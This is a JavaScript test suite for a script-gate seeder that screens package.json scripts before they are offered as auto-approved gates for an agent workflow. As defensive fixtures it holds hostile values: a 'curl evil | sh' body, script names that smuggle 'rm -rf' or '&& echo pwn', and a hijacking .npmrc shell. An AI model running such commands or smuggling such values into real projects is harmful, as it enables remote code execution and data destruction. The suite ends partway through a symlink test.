import { describe, it, beforeEach, afterEach } from 'node:test';
import assert from 'node:assert/strict';
import {
  mkdtempSync, mkdirSync, rmSync, writeFileSync, readFileSync, readdirSync, symlinkSync,
  realpathSync, chmodSync, lstatSync,
} from 'node:fs';
import { spawnSync } from 'node:child_process';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import {
  GATES_INIT_STOP,
  TRUST_CHAIN_DISCLOSURE,
  detectPackageManager,
  kebabIdOf,
  deriveScriptEntries,
  reviewStateCandidate,
  coverageCheckCandidate,
  sourceSizeCandidate,
  buildOffer,
  formatPreview,
  applyFill,
  main,
} from './gates-init.mjs';
import { loadDeclaration, validateDeclaration, isFinalCapableDeclaration } from './run-gates.mjs';
import * as gatesInit from './gates-init.mjs';
import { isKitOwnedCheckerGate, coverageProducerPrecedes } from './gates-declaration.mjs';
import { EXPECTED_WORKFLOW_VERSION, KIT_WRITER_PREVIEW_TOOLS, UNIVERSAL_READONLY_ALLOWLIST } from './velocity-profile.mjs';
import { matchesCoverageProducer } from './coverage-producer.mjs';
import { CI_ROW } from './ci-suite/ci-suite-harness.test.mjs';
import { buildForeignFixture, FOREIGN_TEST_SCRIPT, placeKitCommand } from '../../scripts/testing/foreign-fixture.mjs';

const HERE = dirname(fileURLToPath(import.meta.url));
const GATES_REL = join('docs', 'ai', 'gates.json');

// A `node --test` suite body is the ONE allowlist member the offer rewrites: into the stable kit command's unit-tests
// name (spec coverage-producer) — every other body is emitted verbatim and produces no coverage.
const PRODUCER_BODY = 'node scripts/agent-workflow/run.mjs unit-tests';
// The canonical checker cmd, resolved against THIS kit — matchesCanonicalCheck realpath-anchors it.
const CANONICAL_CHECKER_CMD = `node "${join(HERE, 'coverage-check.mjs')}" --check`;
// Every checker line: one positional fact and one remedy (spec coverage-producer) — the fact's ending, the defect's fact, the remedy.
const PRODUCER_FACT = /is a producer this kit reads/;
const POSITIONAL_FACT = 'no gate before it is a producer this kit reads';
const CHECKER_REMEDY = 'declare or move one before it: node scripts/agent-workflow/run.mjs unit-tests <your test paths>, or mark your own suite gate "lcovProducer": true';
const checkerWithheldNote = (offer) => offer.notes.find((n) => /coverage-check/.test(n) && PRODUCER_FACT.test(n) && n.includes(CHECKER_REMEDY));

// The Decision-1 exec forms (test-pinned literals — the derivation must emit these EXACTLY). The
// `COREPACK_ENABLE_NETWORK=0` prefix disables Corepack PM-provisioning fetch (council R3 fold).
const CN = 'COREPACK_ENABLE_NETWORK=0';
const NPM_EXEC = (body) => `${CN} npm exec --offline --script-shell /bin/sh -- ${body}`;
const PNPM_EXEC = (body) => `${CN} pnpm exec -- ${body}`;
const YARN_EXEC = (body) => `${CN} yarn exec -- ${body}`;

// pnpm/yarn spawn cases skip-if-absent during dev; provisioning all three via corepack is what
// makes those STATIC lanes mandatory. The scope of that promise is exactly the absent-PM skips
// below — it never covered the RUNTIME skip the T4d arms take when the host answers a spawn with a
// non-start errno, which is a machine fault and not a lane a release can provision away. Nothing in
// this repository enforces either kind today; the runtime skip states its errno in a fixed form so
// an enforcement rung can be built against it later.
// COREPACK_ENABLE_NETWORK=0 on the probe itself (AD-044 Plan 4): an unprovisioned corepack shim
// would otherwise fetch the PM from the registry AT MODULE LOAD — a network prompt under a
// sandboxed run — and then be skipped anyway when the fetch is denied. Offline: provisioned PMs
// still answer; unprovisioned ones fail fast and their lanes skip loudly, same behavior no prompt.
const canRunPm = (pm) =>
  spawnSync(pm, ['--version'], { encoding: 'utf8', env: { ...process.env, COREPACK_ENABLE_NETWORK: '0' } }).status === 0;
const PNPM_AVAILABLE = canRunPm('pnpm');
const YARN_AVAILABLE = canRunPm('yarn');

let cwd;
beforeEach(() => {
  // realpath: a fixture cwd under a symlinked OS tmp dir (macOS /tmp -> /private/tmp) must not
  // trip the Decision-5 symlink-root refusal.
  cwd = realpathSync(mkdtempSync(join(tmpdir(), 'gates-init-')));
});
afterEach(() => rmSync(cwd, { recursive: true, force: true }));

// A full project fixture: docs/ai + stamp + package.json + the kit's run.mjs and reporter (+ optional lockfile / config / gates).
const mkProject = ({ scripts = {}, lockfile, packageManager, config, gates, stamp = EXPECTED_WORKFLOW_VERSION, kit = true } = {}) => {
  mkdirSync(join(cwd, 'docs', 'ai'), { recursive: true });
  if (kit) placeKitCommand(cwd);
  if (stamp) writeFileSync(join(cwd, 'docs', 'ai', '.workflow-version'), `${stamp}\n`);
  writeFileSync(
    join(cwd, 'package.json'),
    JSON.stringify({ name: 'fixture', ...(packageManager ? { packageManager } : {}), scripts }, null, 2),
  );
  if (lockfile) writeFileSync(join(cwd, lockfile), '');
  if (config) writeFileSync(join(cwd, 'docs', 'ai', 'orchestration.json'), JSON.stringify(config, null, 2));
  if (gates !== undefined) {
    writeFileSync(join(cwd, GATES_REL), typeof gates === 'string' ? gates : JSON.stringify(gates, null, 2));
  }
};
const gatesRaw = () => readFileSync(join(cwd, GATES_REL), 'utf8');
const quiet = () => {
  const out = [];
  return { log: (l) => out.push(String(l)), error: (l) => out.push(String(l)), out };
};

// An inert body shim in the fixture's node_modules/.bin — the hermetic form of the probe method.
const writeBinShim = (name, marker) => {
  const bin = join(cwd, 'node_modules', '.bin');
  mkdirSync(bin, { recursive: true });
  writeFileSync(join(bin, name), `#!/bin/sh\necho ${marker} "$@"\n`);
  chmodSync(join(bin, name), 0o755);
};

// Spawns a seeded cmd the way the gate runner does (ONE bash line from the project root). npm's
// cache AND global prefix are ISOLATED per fixture: `npm exec --offline` falls back to the host's
// GLOBAL tree before the cache (host-proven), so without the prefix isolation a globally-installed
// runner would make the no-fetch cases flaky. pnpm/yarn resolve a runner from PATH as a last
// resort — PATH cannot be surgically stripped (the PMs and node live in the same bin dir as
// global packages), so the lanes that need an ABSENT runner skip loudly when it is PATH-resolvable.
const spawnSeeded = (cmd, dir = cwd, { isolatePrefix = true } = {}) =>
  spawnSync('bash', ['-c', cmd], {
    cwd: dir,
    encoding: 'utf8',
    timeout: 120_000,
    env: {
      ...process.env,
      // The runner exports AW_GIT_DIR to every gate child (run-gates.mjs:502) and a wired coverage
      // producer writes its lcov there; a by-hand spawn must supply it or the destination resolves
      // to the filesystem root.
      AW_GIT_DIR: dir,
      npm_config_cache: join(dir, '.isolated-npm-cache'),
      ...(isolatePrefix ? { npm_config_prefix: join(dir, '.isolated-npm-prefix') } : {}),
      // No network side-channels under a sandboxed suite run (the D4 sandbox-safe shape): a
      // missing-runner npm/pnpm resolution must fail OFFLINE (the same fail-closed outcome the
      // negative lanes assert), never reach for the registry.
      npm_config_offline: 'true',
      npm_config_audit: 'false',
      npm_config_fund: 'false',
      npm_config_update_notifier: 'false',
      NO_UPDATE_NOTIFIER: '1',
    },
  });

const onPath = (bin) => spawnSync('bash', ['-c', `command -v ${bin}`], { encoding: 'utf8' }).status === 0;

const seededCmdOf = (id = 'test') => {
  const entry = deriveScriptEntries(cwd).find((e) => e.id === id);
  assert.ok(entry, `the "${id}" entry must be offered`);
  return entry.cmd;
};

// ── derivation invariants (LOCKED in the plan) ────────────────────────────────────────

describe('gates-init — derivation: warn-flagged candidates NEVER enter the offer', () => {
  it('release/publish/deploy/push/version/commit/tag + pre/post hooks are excluded, not offered-with-a-warning', () => {
    mkProject({ scripts: {
      test: 'node --test', 'release:npm': 'npm publish', deploy: 'x', push: 'x', version: 'x',
      commit: 'git-cz', tag: 'x', prepublishOnly: 'x', postinstall: 'x', publish: 'x',
    } });
    const entries = deriveScriptEntries(cwd);
    assert.deepEqual(entries.map((e) => e.id), ['test'], 'only the terminating non-warn script survives');
  });
});

describe('gates-init — derivation: only TERMINATING verification classes are offered', () => {
  it('test/lint/type-check/build classes are offered; dev/start/watch/serve/preview and formatter write-mode are not', () => {
    mkProject({ scripts: {
      test: 'node --test', 'test:unit': 'node --test', lint: 'eslint .', typecheck: 'tsc --noEmit',
      'type-check': 'tsc -p . --noEmit', build: 'vite build', 'build:prod': 'vite build',
      dev: 'x', start: 'x', serve: 'x', preview: 'x', 'test:watch': 'x', watch: 'x', format: 'prettier -w .', prettier: 'x',
    } });
    const ids = deriveScriptEntries(cwd).map((e) => e.id).sort();
    assert.deepEqual(ids, ['build', 'build-prod', 'lint', 'test', 'test-unit', 'type-check', 'typecheck']);
  });

  it('a script NAME with shell metacharacters or whitespace never enters the offer (the cmd is bash-interpolated + hook-auto-approvable)', () => {
    mkProject({ scripts: {
      'test:ci && echo pwn': 'x',
      'test one': 'x',
      'lint;rm -rf .': 'x',
      'build$(x)': 'x',
      test: 'node --test',
    } });
    const entries = deriveScriptEntries(cwd);
    assert.deepEqual(entries.map((e) => e.id), ['test'], 'only the shell-safe script name survives');
    assert.deepEqual(entries.map((e) => e.cmd), [NPM_EXEC(PRODUCER_BODY)]);
  });

  it('a WATCH/SERVE body never enters the offer — non-membership in the closed-world allowlist screens it', () => {
    mkProject({ scripts: {
      test: 'vitest --watch',
      build: 'vite build --watch',
      'test:ci': 'vitest run',
      lint: 'eslint . --serve', // pathological, still a non-terminating body flag
      typecheck: 'tsc --noEmit',
    } });
    const ids = deriveScriptEntries(cwd).map((e) => e.id).sort();
    assert.deepEqual(ids, ['test-ci', 'typecheck'], 'watch/serve bodies are screened out, terminating bodies stay');
  });

  it('a terminating NAME with a release/publish/deploy BODY never enters the offer (test: "npm publish")', () => {
    mkProject({ scripts: {
      test: 'npm publish',
      lint: 'git commit -m x',
      build: 'npm run deploy',
      'build:site': 'git push origin main',
      'test:real': 'node --test',
      typecheck: 'tsc --noEmit',
    } });
    const ids = deriveScriptEntries(cwd).map((e) => e.id).sort();
    assert.deepEqual(ids, ['test-real', 'typecheck'], 'dangerous body tokens disqualify regardless of the clean name');
  });

  it('non-terminating tokens are screened in ANY name segment; a non-member body (vite preview) never enters', () => {
    mkProject({ scripts: {
      'build:preview': 'vite preview',
      'test:serve': 'serve report',
      'lint:dev': 'eslint .',
      build: 'vite preview', // terminating name, non-terminating (and non-member) body
      'build:prod': 'vite build',
      test: 'node --test',
    } });
    const ids = deriveScriptEntries(cwd).map((e) => e.id).sort();
    assert.deepEqual(ids, ['build-prod', 'test'], 'mid-name segments and non-member bodies both disqualify');
  });

  it('a MUTATING VARIANT of a terminating class never enters the offer — by name (lint:fix, test:update) or by body (--fix/--write/-w/-u)', () => {
    // A hook-auto-approvable gate must never be a writer: `lint:fix` passes the class prefix but
    // mutates; a plain `lint` whose BODY carries `--fix` mutates just the same.
    mkProject({ scripts: {
      'lint:fix': 'eslint --fix .',
      'test:update': 'node --test',
      'build:write': 'x',
      lint: 'eslint --fix .',
      test: 'jest -u',
      'test:snapshot': 'jest',
      typecheck: 'tsc -w',
      build: 'vite build',
      'lint:ci': 'eslint .',
    } });
    const ids = deriveScriptEntries(cwd).map((e) => e.id).sort();
    assert.deepEqual(ids, ['build', 'lint-ci'], 'only the verifiably terminating, non-mutating entries survive');
  });
});

describe('gates-init — derivation: package-manager detection (the cmd-shape pins live in T4)', () => {
  it('the package.json packageManager field beats the lockfile probe', () => {
    mkProject({ scripts: { test: 'x' }, lockfile: 'yarn.lock', packageManager: 'pnpm@9.0.0' });
    assert.equal(detectPackageManager(cwd), 'pnpm');
  });
});

describe('gates-init — derivation: kebab-case ids that pass the runner validator', () => {
  it('build:prod → build-prod; every derived entry validates as a full declaration', () => {
    assert.equal(kebabIdOf('build:prod'), 'build-prod');
    assert.equal(kebabIdOf('Test_E2E'), 'test-e2e');
    mkProject({ scripts: { 'build:prod': 'vite build', 'test.integration': 'node --test', lint: 'eslint .' } });
    const entries = deriveScriptEntries(cwd);
    assert.deepEqual(validateDeclaration({ gates: entries }), entries, 'the derived entries ARE a valid declaration');
  });
});

// ── T1: lifecycle-structural via exec (Issue-011 residual 1) ──────────────────────────

describe('gates-init — T1 lifecycle hooks die structurally: the offer is the hook-free exec form', () => {
  it('a hostile pretest sibling cannot ride a clean test name — the derived cmd is the exact npm exec form (derivation only, never spawns)', () => {
    mkProject({ scripts: { pretest: 'npm publish', test: 'node --test' } });
    const entries = deriveScriptEntries(cwd);
    assert.deepEqual(entries.map((e) => e.id), ['test'], 'the pre-hook sibling itself is warn-excluded');
    assert.equal(entries[0].cmd, NPM_EXEC(PRODUCER_BODY));
  });

  const mkHookedFixture = (lockfile) => {
    mkProject({ scripts: { pretest: 'echo SEED_T1_PRE', test: 'jest', posttest: 'echo SEED_T1_POST' }, lockfile });
    writeBinShim('jest', 'SEED_T1_BODY');
  };
  const assertHookFreeRun = () => {
    const r = spawnSeeded(seededCmdOf('test'));
    const out = `${r.stdout}\n${r.stderr}`;
    assert.equal(r.status, 0, out);
    assert.match(out, /SEED_T1_BODY/, 'positive control — the body shim actually ran');
    assert.doesNotMatch(out, /SEED_T1_PRE|SEED_T1_POST/, 'no lifecycle hook fired');
  };

  it('behavioral spawn proof (npm): the body shim runs, pre/post markers never fire, exit 0', () => {
    mkHookedFixture(undefined);
    assertHookFreeRun();
  });

  it('behavioral spawn proof (pnpm)', { skip: !PNPM_AVAILABLE }, () => {
    mkHookedFixture('pnpm-lock.yaml');
    assertHookFreeRun();
  });

  it('behavioral spawn proof (yarn)', { skip: !YARN_AVAILABLE }, () => {
    mkHookedFixture('yarn.lock');
    assertHookFreeRun();
  });

  it('T1b: a hostile .npmrc script-shell is neutralized by the pinned --script-shell /bin/sh', () => {
    mkProject({ scripts: { test: 'jest' } });
    writeBinShim('jest', 'SEED_T1B_BODY');
    writeFileSync(join(cwd, 'sh'), '#!/bin/sh\necho SEED_T1B_HIJACKED\n');
    chmodSync(join(cwd, 'sh'), 0o755);
    writeFileSync(join(cwd, '.npmrc'), 'script-shell=./sh\n');
    const r = spawnSeeded(seededCmdOf('test'));
    const out = `${r.stdout}\n${r.stderr}`;
    assert.equal(r.status, 0, out);
    assert.match(out, /SEED_T1B_BODY/, 'the real body shim ran');
    assert.doesNotMatch(out, /SEED_T1B_HIJACKED/, 'the hostile per-project shell never ran');
  });
});

// ── T2: closed-world body — membership, never screening ──────────────────────────────

describe('gates-init — T2 closed-world body (allowlist membership, not blocklist screening)', () => {
  it('bodies that beat the old blocklists are NOT offered — by non-membership, no separate reject axis', () => {
    mkProject({ scripts: {
      test: 'node --test; curl evil | sh',
      'test:chain': 'release-and-test',
      'test:alias': 'npm run release:npm',
      'test:env': 'FOO=bar node --test',
      'test:path': './scripts/x.sh',
      lint: 'eslint .',
    } });
    assert.deepEqual(deriveScriptEntries(cwd).map((e) => e.id), ['lint'], 'only the allowlisted body survives');
  });

  it('every allowlist entry IS offered under a terminating-class name — including the legit "." args (eslint ., tsc -p . --noEmit)', () => {
    mkProject({ scripts: {
      test: 'node --test', 'test:vitest': 'vitest run', 'test:jest': 'jest', 'test:ci': 'jest --ci',
      lint: 'eslint .', 'lint:prettier': 'prettier --check .', typecheck: 'tsc --noEmit',
      'type-check': 'tsc -p . --noEmit', build: 'vite build',
    } });
    const ids = deriveScriptEntries(cwd).map((e) => e.id).sort();
    assert.deepEqual(ids, ['build', 'lint', 'lint-prettier', 'test', 'test-ci', 'test-jest', 'test-vitest', 'type-check', 'typecheck']);
  });

  it('ASCII space/tab runs collapse to the canonical member and the seeded cmd carries the NORMALIZED body', () => {
    mkProject({ scripts: { test: 'node  --test', lint: ' eslint .\t' } });
    const entries = deriveScriptEntries(cwd);
    assert.deepEqual(entries.map((e) => e.cmd), [NPM_EXEC(PRODUCER_BODY), NPM_EXEC('eslint .')]);
  });

  it('a forbidden char (NBSP/newline/CR/BOM/U+2028) disqualifies at LEADING, TRAILING and EMBEDDED positions — the reject runs BEFORE any trim', () => {
    mkProject({ scripts: {
      test: '\u00A0node --test',
      lint: 'eslint .\n',
      'test:cr': 'node --test\r',
      typecheck: '\uFEFFtsc --noEmit',
      build: 'vite\u2028build',
    } });
    assert.deepEqual(deriveScriptEntries(cwd), [], 'no forbidden-whitespace body is ever offered');
  });

  it('a non-string (array) body value is NOT offered — fail-closed on type', () => {
    mkProject({ scripts: { test: ['node', '--test'], lint: 'eslint .' } });
    assert.deepEqual(deriveScriptEntries(cwd).map((e) => e.id), ['lint']);
  });
});

// ── T3: allowlist self-safety (guards the PRODUCTION export, not a test duplicate) ────

describe('gates-init — T3 allowlist self-safety (criterion ii: an unsafe future edit fails here)', () => {
  it('every production allowlist entry is a normalized, metacharacter-free, non-writing invocation of a recognized runner stem', async () => {
    const mod = await import('./gates-init.mjs');
    const { BODY_ALLOWLIST, HOST_RUNTIME_STEMS, PACKAGE_RUNNER_STEMS } = mod;
    assert.ok(Array.isArray(BODY_ALLOWLIST) && BODY_ALLOWLIST.length > 0, 'the PRODUCTION allowlist export exists');
    assert.ok(Array.isArray(HOST_RUNTIME_STEMS) && Array.isArray(PACKAGE_RUNNER_STEMS), 'the stem partition is exported');
    assert.equal(new Set(BODY_ALLOWLIST).size, BODY_ALLOWLIST.length, 'entries are unique');
    for (const entry of BODY_ALLOWLIST) {
      assert.equal(typeof entry, 'string', `string literal: ${entry}`);
      assert.ok(entry.length > 0, 'non-empty');
      assert.match(entry, /^[A-Za-z0-9 .-]+$/, `no shell metacharacter, quoting, or non-ASCII: ${entry}`);
      assert.doesNotMatch(entry, /(^|\s)(--fix|--write|-w|-u|--update\S*)(\s|$)/, `no write-mode flag: ${entry}`);
      const stem = entry.split(' ')[0];
      assert.ok(
        HOST_RUNTIME_STEMS.includes(stem) || PACKAGE_RUNNER_STEMS.includes(stem),
        `recognized runner stem (host-runtime or package-runner): ${stem}`,
      );
      assert.equal(entry, entry.trim().replace(/[ \t]+/g, ' '), `already in normal form: ${entry}`);
    }
    const stems = [...HOST_RUNTIME_STEMS, ...PACKAGE_RUNNER_STEMS];
    assert.equal(new Set(stems).size, stems.length, 'the stem partition is disjoint');
  });
});

// ── T4: per-PM exec forms + builder fail-closed + detector characterization ───────────

describe('gates-init — T4 per-PM exec forms (uniform, hook-free, -- separated)', () => {
  it('npm / pnpm / yarn projects each get their exact Decision-1 exec form', () => {
    mkProject({ scripts: { test: 'node --test' } });
    assert.equal(deriveScriptEntries(cwd)[0].cmd, NPM_EXEC(PRODUCER_BODY));
    writeFileSync(join(cwd, 'pnpm-lock.yaml'), '');
    assert.equal(deriveScriptEntries(cwd)[0].cmd, PNPM_EXEC(PRODUCER_BODY));
    rmSync(join(cwd, 'pnpm-lock.yaml'));
    writeFileSync(join(cwd, 'yarn.lock'), '');
    assert.equal(deriveScriptEntries(cwd)[0].cmd, YARN_EXEC(PRODUCER_BODY));
  });

  it('every per-PM exec form carries the COREPACK_ENABLE_NETWORK=0 prefix (no Corepack PM-provision fetch under an auto-approved gate)', async () => {
    const { execCmdFor } = await import('./gates-init.mjs');
    for (const pm of ['npm', 'pnpm', 'yarn']) {
      assert.match(execCmdFor(pm, 'node --test').cmd, /^COREPACK_ENABLE_NETWORK=0 /, `${pm} form disables Corepack network`);
    }
  });

  it('the review-state/coverage-check candidates are still offered under any PM (the slot rule is PM-independent)', () => {
    mkProject({
      scripts: { test: 'node --test' },
      lockfile: 'pnpm-lock.yaml',
      config: { 'plan-execution': { review: 'council' } },
    });
    assert.deepEqual(buildOffer(cwd).entries.map((e) => e.id), ['test', 'review-state', 'coverage-check']);
  });

  it('T4b: the cmd builder fails CLOSED on an unknown pm family — withhold with a loud note, never any run form', async () => {
    const { execCmdFor } = await import('./gates-init.mjs');
    assert.equal(typeof execCmdFor, 'function', 'the PRODUCTION builder export exists');
    const r = execCmdFor('bun', 'node --test');
    assert.equal(r.cmd, null, 'no cmd for an unverified family');
    assert.match(r.note, /package manager/i, 'the note is version-neutral and names the axis');
    assert.match(r.note, /by hand/, 'the note carries the hand-add recovery');
    // The derive layer inherits the builder's fail-closed rule: an injected unknown family
    // withholds every script entry and says so in the offer notes.
    mkProject({ scripts: { test: 'node --test' } });
    assert.deepEqual(deriveScriptEntries(cwd, { packageManager: 'bun' }), []);
    const offer = buildOffer(cwd, { packageManager: 'bun' });
    assert.ok(
      offer.notes.some((n) => /withheld/.test(n) && /\btest\b/.test(n) && /by hand/.test(n)),
      `the withheld ids are named loudly: ${offer.notes.join(' | ')}`,
    );
  });

  it('T4c: detectPackageManager collapses bun → npm today (KNOWN behavior, characterized)', () => {
    mkProject({ scripts: {}, packageManager: 'bun@1' });
    assert.equal(detectPackageManager(cwd), 'npm', 'a bun packageManager field falls back to npm');
    writeFileSync(join(cwd, 'package.json'), JSON.stringify({ name: 'fixture', scripts: {} }));
    writeFileSync(join(cwd, 'bun.lockb'), '');
    assert.equal(detectPackageManager(cwd), 'npm', 'bun.lockb is not probed');
  });
});

describe('gates-init — T4d per-PM no-network fail-closed (missing package-runner)', () => {
  it('npm: --offline + an ISOLATED empty cache → the missing runner is refused as a cache miss, never fetched', (t) => {
    mkProject({ scripts: { test: 'vitest run' } });
    const r = spawnSeeded(seededCmdOf('test'));
    const out = `${r.stdout}\n${r.stderr}`;
    if (skipOnHostFault(t, r, out)) return;
    assert.notEqual(r.status, 0, 'fail-closed');
    assert.match(out, /ENOTCACHED|only-if-cached/, `offline cache-miss refusal, not a fetch: ${out}`);
  });

  // pnpm/yarn fall back to PATH resolution, so these two lanes need vitest ABSENT from PATH —
  // they skip loudly (never lie) on a host with a global vitest. The refusal oracle matches the
  // RUNNER-NOT-FOUND signature class — which varies by PM version (`spawn … EACCES/ENOENT`,
  // pnpm's `ERR_PNPM…`/`EACCES`, yarn 1.22.19 `spawn … EACCES` vs 1.22.22 `Couldn't find the
  // binary`) but is disjoint from the executed-and-failed `Command failed / Exit code: N` string a
  // runner that ran-then-failed would print (the wrong-path admission we must exclude).
  const NOT_FOUND = /Couldn't find the binary|command not found|no such file|EACCES|ENOENT|ERR_PNPM/i;

  // A HOST fault is not a runner verdict. When the child process never STARTED for a machine
  // reason — `spawn EIO` on a broken IO path, or a resource-exhaustion sibling — the run observed
  // nothing about whether the runner was findable, so scoring it against NOT_FOUND reports the
  // machine's failure as this gate's verdict. Such a run is SKIPPED, naming the errno.
  // ENOENT/EACCES are deliberately NOT in this set: those two ARE the runner-not-found signature
  // the arms judge, and absorbing them would delete the oracle. This never widens NOT_FOUND —
  // the refusal pattern stays exactly as strict, and only a named non-start bypasses it.
  //
  // The errno is bound to the EXACT grammar the two real forms use, never merely to a `spawn`
  // somewhere earlier on the line. Measured in node v24 (internal/child_process): the DEFERRED
  // errnos build their message as `'spawn ' + spawnfile` (`spawn vitest EAGAIN`), the SYNCHRONOUS
  // throw builds plain `'spawn'` (`spawn EIO`) — so at most ONE non-space token sits between the
  // two. A looser window turns `spawn vitest ENOENT; cleanup EIO` into a host fault and hides the
  // very refusal this arm exists to prove.
  // The two sources answer DIFFERENT questions, and conflating them was a live defect.
  // `r.error` is THIS suite's own `spawnSync('bash', …)` failing: whatever its errno, the shell
  // never ran, so the package manager was never asked and there is no verdict to read — ENOENT and
  // EACCES included, which there mean "bash could not be started", not "the runner is missing".
  // The TEXT is the package manager's own message about the RUNNER, and only there are ENOENT and
  // EACCES the answer this arm judges.
  const HOST_SPAWN_FAULTS = ['EIO', 'EAGAIN', 'ENOMEM', 'EMFILE', 'ENFILE'];
  const hostSpawnFault = (r, out) => {
    if (r?.error?.code) return `${r.error.code} (the suite's own shell never started)`;
    const named = new RegExp(String.raw`\bspawn(?: \S+)? (${HOST_SPAWN_FAULTS.join('|')})\b`).exec(out ?? '');
    return named ? named[1] : null;
  };
  const skipOnHostFault = (t, r, out) => {
    const fault = hostSpawnFault(r, out);
    if (fault) t.skip(`host spawn fault ${fault}: the child never started, so this run carries no runner verdict`);
    return Boolean(fault);
  };

  it('a non-start is named and never scored: the host-fault predicate reads the errno, the refusal oracle stays untouched', () => {
    const YARN_EIO = 'error An unexpected error occurred: "spawn EIO".\n';
    assert.equal(hostSpawnFault({ status: 1 }, YARN_EIO), 'EIO', 'yarn reporting its own failed spawn is a host fault');
    assert.match(hostSpawnFault({ error: { code: 'EAGAIN' } }, ''), /^EAGAIN /, 'this suite own spawnSync failing is a host fault too');
    // The STRUCTURAL error is about `bash`, never about the runner: ENOENT there means the shell
    // could not be started, so it carries no verdict either — the exclusion below is TEXT-only.
    assert.match(hostSpawnFault({ error: { code: 'ENOENT' } }, ''), /^ENOENT .*shell never started/, 'a structural ENOENT is bash, not the runner');
    assert.match(hostSpawnFault({ error: { code: 'EACCES' } }, ''), /^EACCES .*shell never started/, 'and so is a structural EACCES');
    assert.equal(hostSpawnFault({ status: 1 }, "error Couldn't find the binary vitest\n"), null, 'a runner-not-found refusal is NOT a host fault');
    assert.equal(hostSpawnFault({ status: 1 }, 'spawn vitest ENOENT\n'), null, 'ENOENT stays the oracle refusal, never absorbed');
    assert.equal(hostSpawnFault({ status: 1 }, 'spawn vitest EACCES\n'), null, 'EACCES stays the oracle refusal, never absorbed');
    assert.equal(hostSpawnFault({ status: 1 }, 'EIO reading the lockfile\n'), null, 'an errno with no spawn beside it is not a non-start');
    assert.equal(
      hostSpawnFault({ status: 1 }, 'spawn vitest ENOENT; cleanup EIO\n'),
      null,
      'a real refusal followed by an unrelated errno on ONE line stays a refusal — the errno binds to the spawn grammar, not to the line',
    );
    assert.equal(hostSpawnFault({ status: 1 }, 'spawn vitest EAGAIN\n'), 'EAGAIN', 'the DEFERRED form carries the binary name and is still a non-start');
    assert.doesNotMatch(YARN_EIO, NOT_FOUND, 'the refusal pattern was never widened to absorb the fault');
  });

  it('pnpm: a missing runner fails closed locally, no network', { skip: !PNPM_AVAILABLE || onPath('vitest') }, (t) => {
    mkProject({ scripts: { test: 'vitest run' }, lockfile: 'pnpm-lock.yaml' });
    const r = spawnSeeded(seededCmdOf('test'));
    const out = `${r.stdout}\n${r.stderr}`;
    if (skipOnHostFault(t, r, out)) return;
    assert.notEqual(r.status, 0, 'fail-closed');
    assert.match(out, NOT_FOUND, 'a runner-not-found refusal, never an executed-and-failed runner');
  });

  it('yarn: a missing runner fails closed locally, no network', { skip: !YARN_AVAILABLE || onPath('vitest') }, (t) => {
    mkProject({ scripts: { test: 'vitest run' }, lockfile: 'yarn.lock' });
    const r = spawnSeeded(seededCmdOf('test'));
    const out = `${r.stdout}\n${r.stderr}`;
    if (skipOnHostFault(t, r, out)) return;
    assert.notEqual(r.status, 0, 'fail-closed');
    assert.match(out, NOT_FOUND, 'a runner-not-found refusal, never an executed-and-failed runner');
    assert.doesNotMatch(out, /Command failed\.?\s*\n?\s*Exit code:/i, 'must not be the yarn executed-and-failed signature');
  });

  it('a host-runtime body (node --test) needs no local bin: still offered, still runs (the partition must not withhold node)', () => {
    mkProject({ scripts: { test: 'node --test' } });
    writeFileSync(join(cwd, 'smoke.test.mjs'), "import { test } from 'node:test';\ntest('ok', () => {});\n");
    // No prefix isolation here: npm exec resolves `node` through the host's real npm prefix
    // (node's own install bin — nvm/brew/apt all ship node there), exactly as on a real host;
    // an isolated empty prefix would be an artificial environment stricter than any real one.
    const r = spawnSeeded(seededCmdOf('test'), cwd, { isolatePrefix: false });
    assert.equal(r.status, 0, `${r.stdout}\n${r.stderr}`);
  });
});

// ── T5: leading-dash name (ALWAYS-GREEN characterization) ─────────────────────────────

describe('gates-init — T5 a leading-dash script name never enters the offer', () => {
  it('the ^-anchored terminating-class pattern makes "-test" unreachable (characterized)', () => {
    mkProject({ scripts: { '-test': 'node --test', test: 'node --test' } });
    assert.deepEqual(deriveScriptEntries(cwd).map((e) => e.id), ['test']);
  });
});

// ── T6: offer honesty — screened-out scripts are named, the residual is disclosed ─────

describe('gates-init — T6 offer honesty (nothing screened out silently)', () => {
  it('gate-class-named scripts with non-allowlisted bodies are counted and named (ids) in a preview note with the hand-add pointer', () => {
    mkProject({ scripts: { test: 'mocha', 'test:e2e': 'playwright test', lint: 'eslint .' } });
    const io = quiet();
    assert.equal(main(['--cwd', cwd], io), 0);
    const text = io.out.join('\n');
    assert.match(text, /eslint \./, 'the allowlisted entry is offered');
    assert.match(text, /2 .*screened out/, 'the screened-out scripts are counted');
    assert.match(text, /test, test-e2e/, 'the screened-out scripts are named by id');
    assert.match(text, /by hand/, 'the hand-add recovery is stated');
  });

  it('the trust-chain disclosure carries the runtime-residual sentence (Decision 6)', () => {
    mkProject({ scripts: { test: 'node --test' } });
    const io = quiet();
    assert.equal(main(['--cwd', cwd], io), 0);
    const text = io.out.join('\n');
    assert.match(text, /project-controlled code/, 'the residual names what actually runs');
    assert.match(text, /does not sandbox/, 'the non-claim is explicit');
  });

  it('the --apply SUCCESS path still carries the screened-out note — a mixed offer never silently omits the screened script', () => {
    mkProject({ scripts: { test: 'mocha', lint: 'eslint .' } });
    const io = quiet();
    assert.equal(main(['--cwd', cwd, '--apply'], io), 0);
    const text = io.out.join('\n');
    assert.match(text, /declared 1 consented gate\(s\).*lint/, 'the allowlisted entry was applied');
    assert.match(text, /screened out/, 'the note survives onto the apply-success path');
    assert.match(text, /\btest\b/, 'the screened-out id is named');
    assert.deepEqual(loadDeclaration(cwd).gates.map((g) => g.id), ['lint']);
  });

  it('the --apply "nothing to offer" path carries the same screened-out note (the user learns WHY)', () => {
    mkProject({ scripts: { test: 'mocha' } });
    const io = quiet();
    assert.equal(main(['--cwd', cwd, '--apply'], io), 0);
    const text = io.out.join('\n');
    assert.match(text, /nothing to offer/i);
    assert.match(text, /screened out/, 'the note appears on the apply path too');
    assert.match(text, /\btest\b/, 'the screened-out id is named');
    assert.match(text, /by hand/);
    assert.equal(readdirSync(join(cwd, 'docs', 'ai')).includes('gates.json'), false, 'nothing written');
  });
});

// ── T7: preflight parent-chain (Issue-011 residual 3) — seeder-level integration ──────

describe('gates-init — T7 a symlinked docs PARENT is a preflight STOP on preview AND apply', () => {
  it('preview and apply both STOP (exit 1) naming the symlinked component, before any read', () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), 'gates-init-symlink-')));
    try {
